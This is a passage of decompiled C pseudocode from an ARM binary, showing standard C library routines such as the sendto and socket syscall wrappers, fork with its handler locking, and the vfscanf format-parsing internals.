  if (*(int *)(DAT_0001bdac + 0x1bd40 + DAT_0001bdb0) == 0) {
    sVar1 = __sys_recvfrom();
    return sVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  sVar1 = __sys_recvfrom(__fd,__buf,__n,__flags,__addr,__addr_len);
  __libc_disable_asynccancel(uVar2);
  return sVar1;
}

// ---- __sys_sendto @ 0001be68 ----

uint __sys_sendto(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001beb0);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1be9c)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- sendto @ 0001beb4 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001bf34 + 0x1bec8 + DAT_0001bf38) == 0) {
    sVar1 = __sys_sendto();
    return sVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  sVar1 = __sys_sendto(__fd,__buf,__n,__flags,__addr,__addr_len);
  __libc_disable_asynccancel(uVar2);
  return sVar1;
}

// ---- socket @ 0001bf84 ----

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__domain) {
    iVar1 = __aeabi_read_tp(__domain,__type,__domain,DAT_0001bfc4);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1bfb0)) = -extraout_r2;
    __domain = -1;
  }
  return __domain;
}

// ---- fork @ 0001e8f4 ----
__pid_t fork(void)

{
  int iVar1;
  int iVar2;
  uint *puVar3;
  uint *puVar4;
  undefined4 uVar5;
  undefined4 extraout_r1;
  uint *extraout_r2;
  uint *extraout_r2_00;
  int *piVar6;
  int *extraout_r2_01;
  int extraout_r2_02;
  uint *extraout_r2_03;
  uint *extraout_r2_04;
  uint uVar7;
  int iVar8;
  int extraout_r3;
  uint uVar9;
  uint uVar10;
  undefined1 *puVar11;
  undefined4 *puVar12;
  int *piVar13;
  int *piVar14;
  int iVar15;
  undefined4 *puVar16;
  undefined1 *puVar17;
  bool bVar19;
  undefined8 uVar20;
  ulonglong uVar21;
  int local_58 [5];
  undefined4 uStack_44;
  undefined4 uStack_40;
  undefined4 local_3c;
  undefined4 uStack_38;
  undefined4 uStack_34;
  undefined1 *puVar18;
  
  iVar2 = DAT_0001ec9c;
  iVar15 = DAT_0001ec98 + 0x1e914;
  do {
    do {
      piVar14 = *(int **)(iVar15 + iVar2);
      if (piVar14 == (int *)0x0) {
        piVar13 = (int *)0x0;
        goto LAB_0001e9f4;
      }
      uVar5 = (*(code *)&SUB_ffff0fa0)();
      uVar7 = piVar14[5];
      uVar20 = CONCAT44(uVar7 + 1,uVar5);
    } while (uVar7 == 0);
    puVar3 = (uint *)(*(int *)(iVar15 + iVar2) + 0x14);
    do {
      uVar9 = *puVar3;
      bVar19 = uVar7 <= uVar9;
      if (uVar9 != uVar7) break;
      uVar20 = (*(code *)&SUB_ffff0fc0)(uVar7,(int)((ulonglong)uVar20 >> 0x20));
      puVar3 = extraout_r2;
      uVar9 = uVar7;
    } while (!bVar19);
  } while (uVar9 != uVar7);
  puVar11 = (undefined1 *)0x0;
  piVar6 = local_58 + 4;
  while( true ) {
    uVar5 = (undefined4)uVar20;
    if ((code *)piVar14[1] != (code *)0x0) {
      uVar5 = (*(code *)piVar14[1])(uVar5,(int)((ulonglong)uVar20 >> 0x20));
    }
    puVar17 = (undefined1 *)((int)piVar6 + -0x10);
    puVar18 = (undefined1 *)((int)piVar6 + -0x10);
    piVar13 = (int *)((int)piVar6 + -0x10);
    *(int **)((int)piVar6 + -0x10) = piVar14;
    piVar14 = (int *)*piVar14;
    *(undefined1 **)((int)piVar6 + -0xc) = puVar11;
    if (piVar14 == (int *)0x0) break;
    do {
      uVar7 = piVar14[5];
      uVar20 = CONCAT44(uVar7 + 1,uVar5);
      puVar3 = (uint *)(piVar14 + 5);
      do {
        uVar9 = *puVar3;
        bVar19 = uVar7 <= uVar9;
        if (uVar9 != uVar7) break;
        uVar20 = (*(code *)&SUB_ffff0fc0)(uVar7);
        puVar3 = extraout_r2_00;
        uVar9 = uVar7;
      } while (!bVar19);
      uVar5 = (undefined4)uVar20;
      puVar11 = puVar18;
      piVar6 = (int *)puVar17;
    } while (uVar9 != uVar7);
  }
LAB_0001e9f4:
  piVar14 = *(int **)(iVar15 + DAT_0001eca0);
  iVar2 = __aeabi_read_tp();
  if (piVar14[2] != iVar2 + -0x490) {
    uVar5 = 1;
    piVar6 = piVar14;
    do {
      iVar8 = *piVar6;
      bVar19 = true;
      if (iVar8 != 0) goto LAB_0001ea40;
      (*(code *)&SUB_ffff0fc0)(0,uVar5);
      uVar5 = extraout_r1;
      piVar6 = extraout_r2_01;
    } while (!bVar19);
    iVar8 = 0;
LAB_0001ea40:
    if (iVar8 != 0) {
      __lll_lock_wait_private(piVar14);
    }
    piVar14[2] = iVar2 + -0x490;
  }
  *(int *)(*(int *)(iVar15 + DAT_0001eca0) + 4) = *(int *)(*(int *)(iVar15 + DAT_0001eca0) + 4) + 1;
  iVar8 = *(int *)(iVar2 + -0x424);
  uVar5 = 0;
  *(int *)(iVar2 + -0x424) = -iVar8;
  software_interrupt(0);
  if (DAT_0001eca4 < 0xfffff001) {
    uVar7 = DAT_0001eca4;
    if (DAT_0001eca4 == 0) {
      piVar14 = *(int **)(iVar15 + DAT_0001ecac);
      if (piVar14 != (int *)0x0) {
        *piVar14 = *piVar14 + 4;
      }
      iVar8 = **(int **)(iVar15 + DAT_0001ecb0);
      puVar12 = (undefined4 *)(iVar15 + DAT_0001ecb4);
      *(undefined4 *)(iVar2 + -0x424) = *(undefined4 *)(iVar2 + -0x428);
      for (; iVar8 != 0; iVar8 = *(int *)(iVar8 + 0x20)) {
        uStack_44 = puVar12[1];
        uStack_40 = puVar12[2];
        local_58[4] = *puVar12;
        *(undefined4 *)(iVar8 + 0x38) = *puVar12;
        *(undefined4 *)(iVar8 + 0x3c) = uStack_44;
        *(undefined4 *)(iVar8 + 0x40) = uStack_40;
      }
      puVar12 = (undefined4 *)(iVar15 + DAT_0001ecb8);
      uStack_38 = puVar12[1];
      uStack_34 = puVar12[2];
      local_3c = *puVar12;
      puVar16 = *(undefined4 **)(iVar15 + DAT_0001eca0);
      *puVar16 = *puVar12;
      puVar16[1] = uStack_38;
      puVar16[2] = uStack_34;
      while (piVar13 != (int *)0x0) {
        if (*(code **)(*piVar13 + 0xc) != (code *)0x0) {
          (**(code **)(*piVar13 + 0xc))();
        }
        iVar2 = *piVar13;
        piVar13 = (int *)piVar13[1];
        *(undefined4 *)(iVar2 + 0x14) = 1;
      }
      *(undefined4 *)(iVar15 + DAT_0001ecbc) = 0;
      return 0;
    }
  }
  else {
    uVar20 = __aeabi_read_tp(DAT_0001eca4,0,DAT_0001eca4,DAT_0001eca8);
    uVar5 = (undefined4)((ulonglong)uVar20 >> 0x20);
    *(int *)((int)uVar20 + *(int *)(extraout_r3 + 0x1eaa8)) = -extraout_r2_02;
    uVar7 = 0xffffffff;
  }
  iVar1 = DAT_0001eca0;
  *(int *)(iVar2 + -0x424) = iVar8;
  puVar3 = *(uint **)(iVar15 + iVar1);
  uVar21 = CONCAT44(uVar5,puVar3);
  uVar9 = puVar3[1];
  puVar3[1] = uVar9 - 1;
  if (uVar9 - 1 == 0) {
    puVar3[2] = 0;
    puVar4 = puVar3;
    do {
      uVar9 = *puVar3;
      uVar21 = ZEXT48(puVar4);
      puVar4 = puVar3;
      do {
        uVar10 = *puVar4;
        bVar19 = uVar9 <= uVar10;
        if (uVar10 != uVar9) break;
        uVar21 = (*(code *)&SUB_ffff0fc0)(uVar9,(int)(uVar21 >> 0x20));
        puVar4 = extraout_r2_03;
        uVar10 = uVar9;
      } while (!bVar19);
      puVar4 = (uint *)uVar21;
    } while (uVar10 != uVar9);
    if (1 < (int)uVar10) {
      uVar21 = CONCAT44((int)(uVar21 >> 0x20) + 0x81,puVar3);
      software_interrupt(0);
    }
  }
  do {
    uVar5 = (undefined4)uVar21;
    if (piVar13 == (int *)0x0) {
      return uVar7;
    }
    if (*(code **)(*piVar13 + 8) != (code *)0x0) {
      uVar5 = (**(code **)(*piVar13 + 8))(uVar5,(int)(uVar21 >> 0x20));
    }
    iVar2 = *piVar13;
    do {
      uVar9 = *(uint *)(iVar2 + 0x14);
      uVar21 = CONCAT44(uVar9 - 1,uVar5);
      puVar3 = (uint *)(iVar2 + 0x14);
      do {
        uVar10 = *puVar3;
        bVar19 = uVar9 <= uVar10;
        if (uVar10 != uVar9) break;
        uVar21 = (*(code *)&SUB_ffff0fc0)(uVar9);
        puVar3 = extraout_r2_04;
        uVar10 = uVar9;
      } while (!bVar19);
      uVar5 = (undefined4)uVar21;
    } while (uVar10 != uVar9);
    if (uVar10 == 1) {
      iVar2 = *piVar13;
      uVar21 = CONCAT44(iVar2,uVar5);
      if (*(int *)(iVar2 + 0x18) != 0) {
        uVar21 = CONCAT44(0x81,*(undefined4 *)(iVar2 + 0x14));
        software_interrupt(0);
      }
    }
    piVar13 = (int *)piVar13[1];
  } while( true );
}

// ---- scan_getwc @ 00021138 ----

size_t scan_getwc(undefined4 *param_1)

{
  size_t sVar1;
  int iVar2;
  int extraout_r3;
  int iVar3;
  wchar_t local_28;
  char local_21 [5];
  
  iVar3 = param_1[4] + -1;
  param_1[4] = iVar3;
  if (iVar3 < 0) {
    sVar1 = 0xffffffff;
    *(byte *)((int)param_1 + 0x19) = *(byte *)((int)param_1 + 0x19) | 2;
  }
  else {
    sVar1 = 0xfffffffd;
    param_1[4] = 0x7fffffff;
    do {
      iVar2 = __scan_getc(param_1);
      if (iVar2 < 0) break;
      local_21[0] = (char)*param_1;
      sVar1 = mbrtowc(&local_28,local_21,1,(mbstate_t *)(param_1 + 7));
      if (-1 < (int)sVar1) goto LAB_000211d4;
    } while (sVar1 == 0xfffffffe);
    if (sVar1 == 0xfffffffd) {
      local_28 = L'\xffffffff';
      sVar1 = 0xffffffff;
LAB_000211d4:
      param_1[9] = local_28;
    }
    else {
      iVar2 = __aeabi_read_tp();
      *(undefined4 *)(iVar2 + *(int *)(extraout_r3 + 0x211ec)) = 0x54;
      *(undefined1 *)((int)param_1 + 0x1b) = 1;
    }
    param_1[4] = iVar3;
  }
  return sVar1;
}

// ---- vfscanf @ 00021210 ----

int vfscanf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  byte bVar1;
  ushort uVar2;
  char cVar3;
  _IO_FILE *p_Var4;
  int iVar5;
  int iVar6;
  undefined4 uVar7;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  ushort uVar8;
  int *extraout_r2;
  int *piVar9;
  int *extraout_r2_00;
  int iVar10;
  uint uVar11;
  uint *puVar12;
  uint uVar13;
  byte *pbVar14;
  ushort uVar15;
  ushort uVar16;
  bool bVar17;
  undefined4 *local_204;
  uint local_200;
  char acStack_1f8 [93];
  char local_19b;
  undefined4 local_f8 [9];
  int local_d4;
  int local_d0;
  uint *local_cc;
  byte *local_c8;
  int local_c4;
  undefined4 local_c0;
  uint local_bc;
  int local_b8;
  byte local_b4;
  undefined1 local_b3;
  uint auStack_af [16];
  int local_6c;
  int local_68;
  FILE *local_64;
  int local_60;
  int local_5c;
  char *local_58;
  undefined1 local_54;
  byte local_53;
  char local_51;
  undefined4 local_50;
  uint local_48;
  int local_40;
  undefined4 local_3c;
  undefined4 local_30;
  uint auStack_2c [2];
  
  local_d4 = -1;
  memset(local_f8,0,0x24);
  p_Var4 = __s->_chain;
  iVar6 = DAT_00021968 + 0x21250;
  if (p_Var4 == (_IO_FILE *)0x0) {
    iVar5 = __aeabi_read_tp();
    if (__s->_old_offset != iVar5 + -0x490) {
      uVar7 = 1;
      piVar9 = &__s->_fileno;
      do {
        iVar10 = *piVar9;
        bVar17 = true;
        if (iVar10 != 0) goto LAB_000212a0;
        (*(code *)&SUB_ffff0fc0)(0,uVar7);
        uVar7 = extraout_r1;
        piVar9 = extraout_r2;
      } while (!bVar17);
      iVar10 = 0;
LAB_000212a0:
      if (iVar10 != 0) {
        __lll_lock_wait_private(&__s->_fileno);
      }
      __s->_old_offset = iVar5 + -0x490;
    }
    __s->_flags2 = __s->_flags2 + 1;
  }
  __init_scan_cookie(&local_6c,__s);
  iVar5 = DAT_00021970;
  local_40 = iVar6 + DAT_0002196c;
  local_54 = *(undefined1 *)((int)&local_64->_flags + 3);
  uVar16 = 1;
  local_30 = local_3c;
  local_c4 = 0;
  local_204 = (undefined4 *)__arg;
LAB_00021870:
  if (*__format != 0) {
    local_53 = local_53 & 1;
    local_b4 = 1;
    local_b3 = 0;
    local_b8 = 0x7fffffff;
    local_5c = 0x7fffffff;
    pbVar14 = (byte *)__format;
    if ((*(ushort *)((uint)(byte)*__format * 2 + *(int *)(iVar6 + iVar5)) & 0x20) != 0) {
      do {
        __format = (char *)pbVar14;
        pbVar14 = (byte *)__format + 1;
      } while ((*(ushort *)((uint)((byte *)__format)[1] * 2 + *(int *)(iVar6 + iVar5)) & 0x20) != 0)
      ;
      local_bc = 0x17;
LAB_0002144c:
      do {
        iVar10 = __scan_getc(&local_6c);
        if (iVar10 < 0) break;
      } while ((*(ushort *)(local_6c * 2 + *(int *)(iVar6 + iVar5)) & 0x20) != 0);
      __scan_ungetc(&local_6c);
      if (local_bc == 0x17) goto LAB_00021860;
LAB_00021490:
      local_5c = local_b8;
      if (local_b8 != 0) {
        if (local_bc == 0x16) goto LAB_0002183c;
        if (local_bc == 0) {
          if (local_b4 != 0) {
            _store_inttype(local_cc,local_c0,local_60,local_60 >> 0x1f);
          }
          goto LAB_00021860;
        }
        if ((int)local_bc < 0x10) {
          iVar10 = __psfs_do_numeric(local_f8,&local_6c);
          if (iVar10 != -1) {
            if (-1 < iVar10) {
              uVar16 = 0;
              goto LAB_00021860;
            }
            uVar16 = 0;
          }
        }
        else if ((int)local_bc < 0x12) {
LAB_000216e0:
          if (0xf < (int)local_bc) {
            puVar12 = auStack_2c;
            if (local_b4 != 0) {
              puVar12 = local_cc;
            }
            local_50 = 0;
            if (local_bc != 0x10) {
              if (local_bc == 0x11) {
                bVar17 = true;
                while (iVar10 = scan_getwc(&local_6c), -1 < iVar10) {
                  uVar16 = 0;
                  if ((local_48 < 0x100) &&
                     ((*(ushort *)(local_48 * 2 + *(int *)(iVar6 + iVar5)) & 0x20) != 0))
                  goto LAB_00021814;
                  *puVar12 = local_48;
                  bVar17 = false;
                  puVar12 = puVar12 + local_b4;
                }
              }
              else {
                bVar17 = true;
                while (iVar10 = scan_getwc(&local_6c), -1 < iVar10) {
                  uVar16 = 0;
                  if (local_48 < 0x100) {
                    if (acStack_1f8[local_48] == '\0') goto LAB_00021814;
                  }
                  else if (local_200 != 0) goto LAB_00021814;
                  *puVar12 = local_48;
                  bVar17 = false;
                  puVar12 = puVar12 + local_b4;
                }
              }
              goto LAB_00021818;
            }
            if (local_5c == 0x7fffffff) {
              local_5c = 1;
            }
            while (iVar10 = scan_getwc(&local_6c), -1 < iVar10) {
              *puVar12 = local_48;
              uVar16 = 0;
              puVar12 = puVar12 + local_b4;
            }
LAB_00021740:
            __scan_ungetc(&local_6c);
            if (local_5c < 1) goto LAB_000216cc;
          }
        }
        else {
          puVar12 = auStack_af;
          if (local_b4 != 0) {
            puVar12 = local_cc;
          }
          if (local_bc == 0x13) {
            if (local_b8 == 0x7fffffff) {
              local_5c = 1;
            }
            while (iVar10 = __scan_getc(&local_6c), -1 < iVar10) {
              *(char *)puVar12 = (char)local_6c;
              uVar16 = 0;
              puVar12 = (uint *)((int)puVar12 + (uint)local_b4);
            }
            goto LAB_00021740;
          }
          if (local_bc == 0x14) {
            uVar15 = 1;
            while ((iVar10 = __scan_getc(&local_6c), -1 < iVar10 &&
                   (uVar2 = *(ushort *)(local_6c * 2 + *(int *)(iVar6 + iVar5)),
                   uVar8 = uVar2 & 0x20, (uVar2 & 0x20) == 0))) {
              *(char *)puVar12 = (char)local_6c;
              puVar12 = (uint *)((int)puVar12 + (uint)local_b4);
              uVar15 = uVar8;
              uVar16 = uVar8;
            }
          }
          else {
            bVar17 = ((byte *)__format)[1] == 0x5e;
            uVar13 = (uint)bVar17;
            pbVar14 = (byte *)__format + 1;
            if (bVar17) {
              pbVar14 = (byte *)__format + 2;
            }
            __format = (char *)pbVar14;
            memset(acStack_1f8,uVar13,0x100);
            bVar1 = *__format;
            local_200 = uVar13 ^ 1;
            if (bVar1 == 0x5d) {
              __format = (char *)((byte *)__format + 1);
            }
            cVar3 = (char)local_200;
            if (bVar1 == 0x5d) {
              local_19b = cVar3;
            }
            while (bVar1 = *__format, bVar1 != 0x5d) {
              if (bVar1 == 0) goto LAB_0002187c;
              pbVar14 = (byte *)__format;
              if (bVar1 == 0x2d) {
                if ((((byte *)__format)[1] != 0x5d) &&
                   (((byte *)__format)[-1] < ((byte *)__format)[1])) {
                  uVar13 = (uint)((byte *)__format)[-1];
                  do {
                    uVar11 = uVar13 + 1;
                    acStack_1f8[uVar13 + 1] = cVar3;
                    uVar13 = uVar11;
                    pbVar14 = (byte *)__format + 1;
                  } while ((int)uVar11 < (int)(uint)((byte *)__format)[1]);
                }
              }
              acStack_1f8[*pbVar14] = cVar3;
              __format = (char *)(pbVar14 + 1);
            }
            if (local_bc == 0x12) goto LAB_000216e0;
            uVar15 = 1;
            while (iVar10 = __scan_getc(&local_6c), -1 < iVar10) {
              uVar16 = 0;
              if (acStack_1f8[local_6c] == '\0') {
                uVar16 = 0;
                break;
              }
              *(char *)puVar12 = (char)local_6c;
              uVar15 = 0;
              puVar12 = (uint *)((int)puVar12 + (uint)local_b4);
            }
          }
          __scan_ungetc(&local_6c);
          if (uVar15 == 0) {
            *(undefined1 *)puVar12 = 0;
            goto LAB_000216cc;
          }
        }
      }
      goto LAB_0002187c;
    }
    if ((byte)*__format == 0x25) {
      __format = (char *)((byte *)__format + 1);
      if (*__format == 0x25) {
        local_bc = 0x16;
      }
      else {
        local_c8 = (byte *)__format;
        iVar10 = __psfs_parse_spec(local_f8);
        if (iVar10 < 0) goto LAB_0002187c;
        __format = (char *)((byte *)__format + iVar10);
        if (local_b4 != 0) {
          if (local_d4 == -2) {
            local_cc = (uint *)*local_204;
            local_204 = local_204 + 1;
          }
          else {
            while( true ) {
              if (local_d0 <= local_d4) break;
              uVar7 = *local_204;
              local_204 = local_204 + 1;
              local_f8[local_d4 + 1] = uVar7;
              local_d4 = local_d4 + 1;
            }
            local_cc = (uint *)local_f8[local_d0];
          }
        }
      }
      if ((DAT_00021974 >> (local_bc & 0xff) & 1U) == 0) goto LAB_0002144c;
      goto LAB_00021490;
    }
LAB_0002183c:
    local_b8 = local_5c;
    uVar13 = __scan_getc(&local_6c);
    if (uVar13 == (byte)*__format) goto LAB_00021860;
    __scan_ungetc(&local_6c);
  }
LAB_0002187c:
  if (((__s->_flags & 8) != 0) || ((*__format != 0 && uVar16 != 0 && ((__s->_flags & 4) != 0)))) {
    local_c4 = -1;
  }
  if ((local_53 & 1) != 0) {
    ungetc(local_68,local_64);
    if (local_60 != 0) {
      local_58 = (char *)0x0;
    }
    local_64->_IO_backup_base = local_58;
  }
  if ((p_Var4 == (_IO_FILE *)0x0) && (iVar6 = __s->_flags2 + -1, __s->_flags2 = iVar6, iVar6 == 0))
  {
    __s->_old_offset = 0;
    do {
      uVar13 = __s->_fileno;
      uVar7 = 0;
      piVar9 = &__s->_fileno;
      do {
        uVar11 = *piVar9;
        bVar17 = uVar13 <= uVar11;
        if (uVar11 != uVar13) break;
        (*(code *)&SUB_ffff0fc0)(uVar13,uVar7);
        uVar7 = extraout_r1_00;
        piVar9 = extraout_r2_00;
        uVar11 = uVar13;
      } while (!bVar17);
    } while (uVar11 != uVar13);
    if (1 < (int)uVar11) {
      software_interrupt(0);
    }
  }
  return local_c4;
LAB_00021814:
  uVar16 = 0;
LAB_00021818:
  __scan_ungetc(&local_6c);
  if ((bVar17) || (local_51 != '\0')) goto LAB_0002187c;
  *puVar12 = 0;
LAB_000216cc:
  local_c4 = local_c4 + (uint)local_b4;
LAB_00021860:
  __format = (char *)((byte *)__format + 1);
  if ((__s->_flags & 8) != 0) goto LAB_0002187c;
  goto LAB_00021870;
}

// ---- __init_scan_cookie @ 00021994 ----

void __init_scan_cookie(int param_1,ushort *param_2)

{
  ushort uVar1;
  int iVar2;
  uint unaff_lr;
  bool bVar3;
  
  *(undefined1 *)(param_1 + 0x19) = 0;
  uVar1 = *param_2;
  *(undefined4 *)(param_1 + 0xc) = 0;
  bVar3 = (uVar1 & 2) != 0;
  if (bVar3) {
    unaff_lr = *(uint *)(param_2 + 0x14);
  }
  if (!bVar3) {
    unaff_lr = uVar1 & 2;
  }
  iVar2 = DAT_000219f8 + 0x219c0 + DAT_000219fc;
  *(ushort **)(param_1 + 8) = param_2;
  *(undefined4 *)(param_1 + 0x38) = 0x2e;
  *(uint *)(param_1 + 0x14) = unaff_lr;
  *(undefined1 *)(param_1 + 0x1b) = 0;
  *(int *)(param_1 + 0x3c) = iVar2;
  *(undefined4 *)(param_1 + 0x34) = 1;
  *(undefined1 *)(param_1 + 0x1a) = 0;
  *(int *)(param_1 + 0x30) = iVar2;
  return;
}

// ---- __scan_getc @ 00021a00 ----

void __scan_getc(undefined4 *param_1)

{
  byte bVar1;
  int iVar2;
  
  iVar2 = param_1[4];
  param_1[4] = iVar2 + -1;
  bVar1 = *(byte *)((int)param_1 + 0x19);
  *param_1 = 0xffffffff;
  if (iVar2 + -1 < 0) {
LAB_00021a60:
    *(byte *)((int)param_1 + 0x19) = bVar1 | 2;
  }
  else {
    if (bVar1 == 0) {
      iVar2 = (*(code *)param_1[0xb])(param_1);
      if (iVar2 == -1) {
        bVar1 = *(byte *)((int)param_1 + 0x19);
        goto LAB_00021a60;
      }
      param_1[1] = iVar2;
    }
    else {
      *(undefined1 *)((int)param_1 + 0x19) = 0;
    }
    param_1[3] = param_1[3] + 1;
    *param_1 = param_1[1];
  }
  return;
}

// ---- __scan_ungetc @ 00021a84 ----

void __scan_ungetc(undefined4 *param_1)

{
  char cVar1;
  undefined1 uVar2;
  int iVar3;
  
  cVar1 = *(char *)((int)param_1 + 0x19);
  iVar3 = param_1[4] + 1;
  param_1[4] = iVar3;
  if (cVar1 == '\x02') {
    *param_1 = param_1[1];
    iVar3 = 0;
  }
  uVar2 = (undefined1)iVar3;
  if (cVar1 != '\x02') {
    if (cVar1 != '\0') {
      return;
    }
    param_1[3] = param_1[3] + -1;
    uVar2 = 1;
  }
  *(undefined1 *)((int)param_1 + 0x19) = uVar2;
  return;
}
